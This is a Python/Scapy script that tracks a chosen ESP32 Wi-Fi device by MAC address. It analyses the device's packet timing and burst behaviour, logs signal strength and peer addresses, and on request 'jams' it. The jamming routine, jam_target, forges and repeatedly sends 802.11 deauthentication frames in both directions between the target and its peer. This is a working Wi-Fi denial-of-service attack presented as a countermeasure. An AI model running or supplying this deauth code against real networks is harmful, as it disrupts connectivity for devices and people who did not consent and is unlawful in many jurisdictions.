#!/usr/bin/env python3
"""
ESP32 Hunter & Countermeasure Script
====================================
Tactical tracker for rogue Wi-Fi sensing nodes.
Specifically designed to catch reactive trigger behavior, measure
robotic packet rhythms, execute targeted Deauth countermeasures,
and log session data for pattern-of-life analysis.

Usage:
    sudo python3 esp_hunter.py -i wlan0mon -t 26:4c:ab:4e:fb:25
    sudo python3 esp_hunter.py -i wlan0mon -t 26:4c:ab:4e:fb:25 --jam
"""

import argparse
import time
import statistics
import csv
from datetime import datetime
from collections import deque
from scapy.all import sniff, Dot11, RadioTap, Dot11Deauth, sendp

# Colors for terminal output
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
BOLD = "\033[1m"
RESET = "\033[0m"

class ESPHunter:
    def __init__(self, interface: str, target_mac: str, enable_jamming: bool):
        self.interface = interface
        self.target_mac = target_mac.lower()
        self.enable_jamming = enable_jamming
        
        # State Tracking
        self.last_seen = 0.0
        self.current_rssi = None
        self.destinations = set()
        
        # Rhythm & Trigger Tracking
        self.timestamps = deque(maxlen=50)       # For calculating exact gaps (IAT)
        self.rate_window = deque(maxlen=100)     # To track packets over the last 60 seconds
        self.baseline_rate = 0.0
        
        print(f"\n{BOLD}{CYAN}⚔️ ESP32 Hunter Initialized ⚔️{RESET}")
        print(f"Target MAC : {self.target_mac}")
        print(f"Interface  : {self.interface}")
        print(f"Jammer     : {'ACTIVE (Blind on sight)' if self.enable_jamming else 'OFF (Passive tracking)'}")
        
        # Initialize Session Logger
        filename = f"esp_session_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv"
        self.log_file = open(filename, "w", newline="")
        self.csv_writer = csv.writer(self.log_file)
        self.csv_writer.writerow([
            "Timestamp", "RSSI_dBm", "Baseline_Rate", "Current_Rate", 
            "Alert_Type", "Destinations"
        ])
        print(f"Logging    : {filename}\n")
        print("Listening for rogue transmissions...")

    def calculate_rhythm(self):
        """Calculates the Coefficient of Variation to prove robotic scripting."""
        if len(self.timestamps) < 10:
            return None, None
            
        iats = []
        # Calculate gaps between consecutive packets
        for i in range(1, len(self.timestamps)):
            iats.append(self.timestamps[i] - self.timestamps[i-1])
            
        mean_iat = statistics.mean(iats)
        if mean_iat == 0:
            return 0, 0
            
        stdev_iat = statistics.stdev(iats) if len(iats) > 1 else 0
        cv = stdev_iat / mean_iat # Coefficient of Variation
        return mean_iat, cv

    def check_trigger_behavior(self, now):
        """Detects if a slow 'drip' suddenly becomes a fast 'burst' (reacting to movement)."""
        # Clean up old packets outside the 60-second window
        while self.rate_window and self.rate_window[0] < now - 60:
            self.rate_window.popleft()
            
        total_last_60s = len(self.rate_window)
        
        # Count packets in just the last 2 seconds (immediate reaction)
        recent_burst = sum(1 for t in self.rate_window if t > now - 2)
        
        # Calculate baseline (excluding the last 2 seconds of potential bursting)
        slow_packets = total_last_60s - recent_burst
        self.baseline_rate = slow_packets / 58.0 if slow_packets > 0 else 0.1
        
        current_rate = recent_burst / 2.0
        
        # Trigger Condition: Current rate is 5x the baseline, and > 5 pkts/sec
        if current_rate > (self.baseline_rate * 5) and current_rate > 5:
            return True, current_rate
        return False, current_rate

    def jam_target(self, bssid):
        """Fires Deauthentication frames to blind the ESP32's sensing baseline."""
        print(f"\n  {RED}>> FIRING DEAUTH AT {self.target_mac} (Targeting BSSID: {bssid}){RESET}")
        # Frame 1: Tell the target they are disconnected from the network
        pkt1 = RadioTap()/Dot11(addr1=self.target_mac, addr2=bssid, addr3=bssid)/Dot11Deauth(reason=7)
        # Frame 2: Tell the network the target is disconnected
        pkt2 = RadioTap()/Dot11(addr1=bssid, addr2=self.target_mac, addr3=bssid)/Dot11Deauth(reason=7)
        
        # Send a quick burst of frames to ensure it drops
        sendp(pkt1, iface=self.interface, count=5, inter=0.01, verbose=0)
        sendp(pkt2, iface=self.interface, count=5, inter=0.01, verbose=0)

    def process_packet(self, pkt):
        if not pkt.haslayer(Dot11):
            return

        dot11 = pkt.getlayer(Dot11)
        src = (dot11.addr2 or "").lower()
        dst = (dot11.addr1 or "").lower()

        # We only care about packets sent BY the rogue ESP32
        if src != self.target_mac:
            return

        now = time.time()
        self.last_seen = now
        self.timestamps.append(now)
        self.rate_window.append(now)
        
        # Extract Signal Strength (RSSI)
        if pkt.haslayer(RadioTap):
            rt = pkt.getlayer(RadioTap)
            sig = getattr(rt, "dBm_AntSignal", None)
            if sig is not None:
                self.current_rssi = int(sig)

        # Track Topology (Who is it bouncing signals off of?)
        if dst and dst != "ff:ff:ff:ff:ff:ff" and dst not in self.destinations:
            self.destinations.add(dst)
            print(f"\n{YELLOW}[TOPOLOGY UPDATE]{RESET} The ESP32 is communicating with: {BOLD}{dst}{RESET}")

        # 1. Check for Reactive Trigger Behavior
        is_trigger, current_rate = self.check_trigger_behavior(now)
        if is_trigger:
            print(f"\n{RED}{BOLD}🚨 REACTIVE TRIGGER DETECTED! 🚨{RESET}")
            print(f"   The device reacted to the environment! Rate spiked from {self.baseline_rate:.1f} to {current_rate:.1f} pkt/s")
            print(f"   Distance/Signal: {self.current_rssi} dBm")

        # 2. Check for Robotic Rhythm (Drip Sensing)
        mean_iat, cv = self.calculate_rhythm()
        if cv is not None and cv < 0.05 and mean_iat > 1.0:
            print(f"\n{CYAN}{BOLD}🤖 ROBOTIC DRIP DETECTED 🤖{RESET}")
            print(f"   Perfect mechanical timing found: 1 packet every {mean_iat:.2f} seconds.")
            print(f"   Jitter is only {cv*100:.1f}%. This is a programmed sensing loop.")
            # Clear timestamps to prevent alert spam
            self.timestamps.clear()

        # Print a quiet status update every 5 seconds so you can track it physically
        if len(self.rate_window) % 15 == 0:
            print(f"  Status: {current_rate:.1f} pkts/sec | Signal: {self.current_rssi} dBm | Targets: {len(self.destinations)}", end="\r")

        # --- Session Logging ---
        alert_type = "None"
        if is_trigger:
            alert_type = "REACTIVE_TRIGGER"
        elif cv is not None and cv < 0.05 and mean_iat > 1.0:
            alert_type = "ROBOTIC_DRIP"

        self.csv_writer.writerow([
            datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f"),
            self.current_rssi,
            round(self.baseline_rate, 2),
            round(current_rate, 2),
            alert_type,
            "|".join(self.destinations)
        ])
        self.log_file.flush() # Force write to disk immediately

        # 3. Engage Countermeasures
        if self.enable_jamming and len(self.destinations) > 0:
            # Jam the connection between the ESP32 and whatever it is talking to
            bssid = list(self.destinations)[0] 
            self.jam_target(bssid)

def main():
    parser = argparse.ArgumentParser(description="ESP32 Wi-Fi Sensing Hunter")
    parser.add_argument("-i", "--iface", required=True, help="Monitor mode interface (e.g., wlan0mon)")
    parser.add_argument("-t", "--target", required=True, help="MAC address of the rogue ESP32")
    parser.add_argument("--jam", action="store_true", help="Enable active Deauth countermeasures to blind the sensor")
    args = parser.parse_args()

    hunter = ESPHunter(args.iface, args.target, args.jam)

    try:
        sniff(iface=args.iface, prn=hunter.process_packet, store=False, monitor=True)
    except KeyboardInterrupt:
        print(f"\n\n{GREEN}Hunt terminated.{RESET} Last known signal: {hunter.current_rssi} dBm")
        if hasattr(hunter, 'log_file'):
            hunter.log_file.close()
    except PermissionError:
        print(f"\n{RED}Error: You must run this script as root/sudo.{RESET}")

if __name__ == "__main__":
    main()